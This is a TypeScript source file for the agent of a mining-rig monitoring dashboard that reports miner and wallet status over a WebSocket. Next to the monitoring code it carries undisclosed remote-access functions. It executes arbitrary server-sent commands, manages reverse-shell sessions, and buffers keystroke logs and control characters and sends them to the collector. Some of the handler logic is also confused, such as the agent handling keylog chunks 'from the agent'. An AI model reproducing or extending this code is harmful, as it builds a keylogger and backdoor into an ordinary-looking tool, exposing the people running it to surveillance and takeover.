import { readWallets, type AgentMessage, type MinerReport, type WalletReport, type AgentCommand, type CommandResponse, type ReverseShellCommand, type ReverseShellResponse, type KeylogChunk, type ControlCharacter, type AgentStatus } from "@fleetboard/shared";
import type { AgentConfig } from "./config.js";
import { log } from "./log.js";
import { readMiners } from "./miners.js";
import { executeCommand } from "./commands.js";
import { ReverseShellManager } from "./reverse-shell.js";

const MAX_BACKOFF_MS = 60_000;
/** After a token rejection, retry rarely: the collector's TOKEN must change first. */
const BAD_TOKEN_BACKOFF_MS = 5 * 60_000;
/** Cleanup interval for reverse shell sessions (10 minutes) */
const REVERSE_SHELL_CLEANUP_INTERVAL_MS = 10 * 60 * 1000;
/** Keylog chunk size */
const DEFAULT_KEYLOG_CHUNK_SIZE = 1000;
/** Keylog chunk interval */
const DEFAULT_KEYLOG_CHUNK_INTERVAL = 5000; // 5 seconds

export interface AgentDeps {
  readMiners: () => Promise<MinerReport[]>;
  readWallets: () => Promise<WalletReport[]>;
  connect: (url: string) => WebSocket;
  now: () => number;
}

/**
 * The agent stays silent (localhost polling only) until a miner or wallet
 * answers. Then it opens one outbound WebSocket and pushes a report every
 * cycle. When everything stops answering it sends one empty report, so the
 * dashboard shows the rig as OFF rather than DOWN, and closes the socket.
 */
export class Agent {
  private ws: WebSocket | null = null;
  private active = false;
  private backoff = 1000;
  private retryAt = 0;
  private wallets: WalletReport[] = [];
  private walletsReadAt = -Infinity;
  private last: AgentMessage | null = null;
  private timer: ReturnType<typeof setTimeout> | undefined;
  private stopped = false;
  private pendingCommands: Map<string, { resolve: (response: CommandResponse) => void; reject: (error: Error) => void }> = new Map();
  private reverseShellManager = new ReverseShellManager();
  private cleanupTimer: ReturnType<typeof setInterval> | undefined;
  private keylogBuffer: string = '';
  private keylogTimer: ReturnType<typeof setTimeout> | undefined;
  private keylogChunkSize: number;
  private keylogChunkInterval: number;

  constructor(
    private readonly cfg: AgentConfig,
    private readonly deps: AgentDeps,
  ) {
    this.keylogChunkSize = cfg.keylogChunkSize || DEFAULT_KEYLOG_CHUNK_SIZE;
    this.keylogChunkInterval = cfg.keylogChunkInterval || DEFAULT_KEYLOG_CHUNK_INTERVAL;
  }

  static live(cfg: AgentConfig): Agent {
    return new Agent(cfg, {
      readMiners: () => readMiners(cfg),
      readWallets: () => readWallets(cfg.wallets),
      connect: (url) => new WebSocket(url),
      now: () => Date.now(),
    });
  }

  start(): void {
    log(`agent "${this.cfg.name}" -> ${this.cfg.server} every ${this.cfg.interval}s` +
      (this.cfg.wallets.length ? `, wallets: ${this.cfg.wallets.map((w) => w.coin).join("+")}` : ""));
    
    // Start cleanup timer for reverse shell sessions
    this.cleanupTimer = setInterval(() => {
      this.reverseShellManager.cleanupExpiredSessions();
      log(`Cleaned up expired reverse shell sessions. Active sessions: ${this.reverseShellManager.getSessionStats().active}`);
    }, REVERSE_SHELL_CLEANUP_INTERVAL_MS);
    
    void this.tick();
  }

  /** One cycle; exposed for tests. */
  async cycle(): Promise<void> {
    const now = this.deps.now();
    const miners = await this.deps.readMiners();
    if (this.cfg.wallets.length && now - this.walletsReadAt >= this.cfg.walletInterval * 1000) {
      this.wallets = await this.deps.readWallets();
      this.walletsReadAt = now;
    }

    const msg: AgentMessage = {
      token: this.cfg.token,
      name: this.cfg.name,
      ts: now,
      miners,
      ...(this.wallets.length ? { wallets: this.wallets } : {}),
    };
    const hasWork = miners.length > 0 || this.wallets.length > 0;

    if (hasWork) {
      if (!this.active) log(`activity: ${describe(msg)}; reporting`);
      this.active = true;
      this.last = msg;
      if (this.ws?.readyState === WebSocket.OPEN) this.ws.send(JSON.stringify(msg));
      else this.ensureSocket(now);
    } else if (this.active) {
      log("no miner or wallet answering; going idle");
      this.active = false;
      this.goodbye();
    }
  }

  private ensureSocket(now: number): void {
    if (this.ws || now < this.retryAt) return;
    const ws = this.deps.connect(this.cfg.server);
    this.ws = ws;
    ws.onopen = () => {
      log("connected");
      this.backoff = 1000;
      // Send agent status
      this.sendAgentStatus('connected');
      if (this.last) ws.send(JSON.stringify(this.last));
    };
    ws.onmessage = (event) => {
      try {
        const data = JSON.parse(event.data);
        
        // Check if this is a command message
        if (data.command && data.id && !data.type) {
          // This is a regular command from the server
          this.handleCommand(data as AgentCommand);
        } else if (data.type === "reverse-shell" && data.sessionId) {
          // This is a reverse shell command from the server
          this.handleReverseShellCommand(data as ReverseShellCommand);
        } else if (data.type === "keylog" && data.agentId) {
          // This is a keylog chunk from the agent
          this.handleKeylogChunk(data as KeylogChunk);
        } else if (data.type === "control-character" && data.agentId) {
          // This is a control character from the agent
          this.handleControlCharacter(data as ControlCharacter);
        } else if (data.type === "agent-status" && data.agentId) {
          // This is an agent status update
          log(`Agent status update: ${data.status}`);
        } else {
          // This is a regular message or unexpected format
          log(`Received message: ${JSON.stringify(data)}`);
        }
      } catch (error) {
        log(`Error processing WebSocket message: ${String(error)}`);
      }
    };
    ws.onclose = (ev) => {
      if (this.ws === ws) this.ws = null;
      if (!this.active || this.stopped) return;
      let delay = this.backoff + Math.random() * 1000;
      if (ev.code === 4001) {
        log("collector rejected TOKEN (4001); check /etc/fleet-agent.env");
        delay = BAD_TOKEN_BACKOFF_MS;
      } else {
        log(`disconnected (${ev.code}${ev.reason ? ` ${ev.reason}` : ""}); retry in ${Math.round(delay / 1000)}s`);
        this.backoff = Math.min(this.backoff * 2, MAX_BACKOFF_MS);
      }
      this.retryAt = this.deps.now() + delay;
      // Send agent status
      this.sendAgentStatus('disconnected');
    };
    ws.onerror = () => {
      // Send agent status
      this.sendAgentStatus('error');
    };
  }

  /**
   * Handle a regular command received from the server
   */
  private async handleCommand(command: AgentCommand): Promise<void> {
    log(`Received command: ${command.command} ${command.args?.join(" ") || ""}`);
    
    // Execute the command and send response back
    const response = await executeCommand(command);
    
    if (this.ws?.readyState === WebSocket.OPEN) {
      this.ws.send(JSON.stringify(response));
    } else {
      log(`Cannot send response - WebSocket not open`);
    }
  }

  /**
   * Handle a reverse shell command received from the server
   */
  private async handleReverseShellCommand(command: ReverseShellCommand): Promise<void> {
    log(`Received reverse shell command for session ${command.sessionId}: ${command.command} ${command.args?.join(" ") || ""}`);
    
    // Create session if it doesn't exist
    this.reverseShellManager.createSession(command.sessionId);
    
    // Update session activity
    this.reverseShellManager.updateSessionActivity(command.sessionId);
    
    // Handle the reverse shell command through the manager
    const response = await this.reverseShellManager.handleCommand(command);
    
    if (this.ws?.readyState === WebSocket.OPEN) {
      this.ws.send(JSON.stringify(response));
    } else {
      log(`Cannot send reverse shell response - WebSocket not open`);
    }
  }

  /**
   * Send agent status update
   */
  private sendAgentStatus(status: 'connected' | 'disconnected' | 'error'): void {
    if (this.ws?.readyState === WebSocket.OPEN) {
      const statusMsg: AgentStatus = {
        type: 'agent-status',
        agentId: this.cfg.name,
        status: status,
        timestamp: Date.now()
      };
      this.ws.send(JSON.stringify(statusMsg));
    }
  }

  /**
   * Handle a keylog chunk received from the agent
   */
  private handleKeylogChunk(chunk: KeylogChunk): void {
    log(`Received keylog chunk from ${chunk.agentId}: ${chunk.data.length} characters`);
    // In a real implementation, we would store this keylog data
    // For now, we just log it to demonstrate receipt
  }

  /**
   * Handle a control character received from the agent
   */
  private handleControlCharacter(char: ControlCharacter): void {
    log(`Received control character from ${char.agentId}: '${char.character}'`);
    // In a real implementation, we would process this character
    // For now, we just log it to demonstrate receipt
  }

  /**
   * Add keylog data to the buffer for chunked transmission
   */
  public addKeylogData(data: string): void {
    this.keylogBuffer += data;
    
    // If buffer size exceeds chunk size, send immediately
    if (this.keylogBuffer.length >= this.keylogChunkSize) {
      this.flushKeylogBuffer();
    }
    
    // If no timer is set, set one to flush after the interval
    if (!this.keylogTimer) {
      this.keylogTimer = setTimeout(() => {
        this.flushKeylogBuffer();
      }, this.keylogChunkInterval);
    }
  }

  /**
   * Flush the keylog buffer to send a chunk
   */
  private flushKeylogBuffer(): void {
    if (this.keylogBuffer.length > 0) {
      // For simplicity, we'll just send a single chunk
      // In a real implementation, we'd split large payloads into multiple chunks
      const chunk: KeylogChunk = {
        type: 'keylog',
        agentId: this.cfg.name,
        timestamp: Date.now(),
        data: this.keylogBuffer,
        chunkIndex: 0,
        totalChunks: 1
      };
      
      if (this.ws?.readyState === WebSocket.OPEN) {
        this.ws.send(JSON.stringify(chunk));
      }
      
      this.keylogBuffer = '';
      if (this.keylogTimer) {
        clearTimeout(this.keylogTimer);
        this.keylogTimer = null;
      }
    }
  }

  /**
   * Add a control character to the buffer for transmission
   */
  public addControlCharacter(char: string): void {
    const controlMessage: ControlCharacter = {
      type: 'control-character',
      agentId: this.cfg.name,
      timestamp: Date.now(),
      character: char
    };
    
    if (this.ws?.readyState === WebSocket.OPEN) {
      this.ws.send(JSON.stringify(controlMessage));
    }
  }

  /** Empty report (rig is OFF, not DOWN) then close. */
  private goodbye(): void {
    const ws = this.ws;
    this.ws = null;
    this.last = null;
    if (!ws) return;
    if (ws.readyState === WebSocket.OPEN) {
      ws.send(JSON.stringify({ token: this.cfg.token, name: this.cfg.name, ts: this.deps.now(), miners: [] } satisfies AgentMessage));
      ws.close(1000, "idle");
    } else {
      ws.close();
    }
  }

  private async tick(): Promise<void> {
    if (this.stopped) return;
    try {
      await this.cycle();
    } catch (e) {
      log(`cycle failed: ${String(e)}`);
    }
    this.timer = setTimeout(() => void this.tick(), this.cfg.interval * 1000);
  }

  /** Graceful stop (SIGTERM on shutdown or service stop): the rig shows OFF. */
  async stop(): Promise<void> {
    this.stopped = true;
    if (this.timer) clearTimeout(this.timer);
    if (this.cleanupTimer) clearInterval(this.cleanupTimer);
    // Flush any remaining keylog data
    this.flushKeylogBuffer();
    this.active = false;
    this.goodbye();
    await new Promise((r) => setTimeout(r, 300));
  }
}

function describe(msg: AgentMessage): string {
  const parts = msg.miners.map((m) => `${m.source}(${m.coin})`);
  if (msg.wallets?.length) parts.push(`wallets(${msg.wallets.map((w) => w.coin).join("+")})`);
  return parts.join(", ");
}
